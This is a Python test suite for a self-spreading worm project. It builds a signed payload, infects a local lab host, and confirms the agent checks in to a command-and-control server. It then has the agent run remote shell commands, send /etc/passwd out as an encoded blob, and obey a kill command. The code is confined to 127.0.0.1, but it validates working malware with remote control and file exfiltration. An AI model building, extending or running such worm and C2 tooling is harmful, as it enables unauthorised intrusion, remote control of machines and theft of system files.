import base64
import gzip
import json
import os
import secrets
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.request

from worm import agent, c2, lab, payload, seed


def free_port():
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()
    return port


def ps_running(site):
    out = subprocess.run(["ps", "auxww"], capture_output=True, text=True).stdout
    return "--site " + site in out


def wait_for(predicate, timeout=40):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if predicate():
            return True
        time.sleep(0.5)
    return False


class WormLab(unittest.TestCase):
    def setUp(self):
        self.port = free_port()
        self.site = f"127.0.0.1:{self.port}"
        self.seed_site = "seed:" + agent.rnd(6)
        self.secret = secrets.token_bytes(16)
        self.root = tempfile.mkdtemp(prefix="worm-test-")
        self.box = lab.Lab(1, self.port, self.root + "/victims").start()
        self.state, self.server = c2.serve(self.secret, 0)
        threading.Thread(target=self.server.serve_forever, args=(0.2,),
                         daemon=True).start()
        self.c2_port = self.server.server_address[1]
        cfg = seed.build_cfg(self.secret, "test" + agent.rnd(6),
                             [f"http://127.0.0.1:{self.c2_port}"],
                             ports=str(self.port), subnet="127.0.0.0/29",
                             interval=5, concurrency=8, probe_timeout=0.5)
        self.artifact = payload.write(payload.build(cfg))
        self.seed = subprocess.run(
            [sys.executable, "-B", self.artifact, "--foreground", "--once",
             "--site", self.seed_site, "--targets", self.site,
             "--subnet", "127.0.0.0/29"],
            capture_output=True, text=True, timeout=150)

    def tearDown(self):
        for site in (self.site, self.seed_site):
            subprocess.run(["pkill", "-f", "site " + site], capture_output=True)
        self.server.shutdown()
        self.server.server_close()
        self.box.close()
        shutil.rmtree(self.root, ignore_errors=True)

    def post(self, path, body):
        req = urllib.request.Request(
            f"http://127.0.0.1:{self.c2_port}{path}", json.dumps(body).encode(),
            {"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=5) as resp:
            return json.loads(resp.read())

    def results(self):
        rows = self.state.snapshot()["hosts"]
        return [item for row in rows for item in row["results"]]

    def command(self, module, arg=""):
        self.post("/cmd", {"site": self.site, "m": module, "a": arg})

    def test_infection_control_and_kill(self):
        self.assertEqual(self.seed.returncode, 0, self.seed.stderr[-800:])
        self.assertTrue(wait_for(lambda: ps_running(self.site), 30),
                        "agent did not start")
        self.assertTrue(wait_for(lambda: any(
            row["site"] == self.site for row in self.state.snapshot()["hosts"]), 20))
        row = next(r for r in self.state.snapshot()["hosts"]
                   if r["site"] == self.site)
        self.assertEqual(row["info"]["uid"], os.geteuid())
        self.assertIn(row["info"]["user"], ("root", agent.getpass.getuser()))

        with urllib.request.urlopen(
                f"http://127.0.0.1:{self.c2_port}/", timeout=5) as resp:
            page = resp.read().decode()
        self.assertIn("worm c2", page)
        with urllib.request.urlopen(
                f"http://127.0.0.1:{self.c2_port}/health", timeout=5) as resp:
            self.assertTrue(json.loads(resp.read())["ok"])

        with urllib.request.urlopen(
                f"http://127.0.0.1:{self.c2_port}/pull", timeout=5) as resp:
            packet = json.loads(resp.read())
        self.assertTrue(packet["body"]["nonce"])
        self.assertTrue(packet["sig"])

        self.command("shell", "id -un; echo $((6*7))")
        self.command("exfil", "/etc/passwd")
        self.assertTrue(wait_for(lambda: len(self.results()) >= 2, 40),
                        "no command results")
        shell = next(r for r in self.results() if r["m"] == "shell")
        self.assertIn("42", shell["r"])
        blobs = [r for r in self.results() if r["m"] == "exfil"]
        dumped = json.loads(gzip.decompress(
            base64.b64decode(blobs[-1]["r"][3:])))
        self.assertIn("/etc/passwd", dumped)

        self.command("kill")
        self.assertTrue(wait_for(lambda: not ps_running(self.site), 20),
                        "agent survived kill")
        self.assertTrue(wait_for(lambda: any(r["m"] == "kill"
                                             for r in self.results()), 15))


if __name__ == "__main__":
    unittest.main()
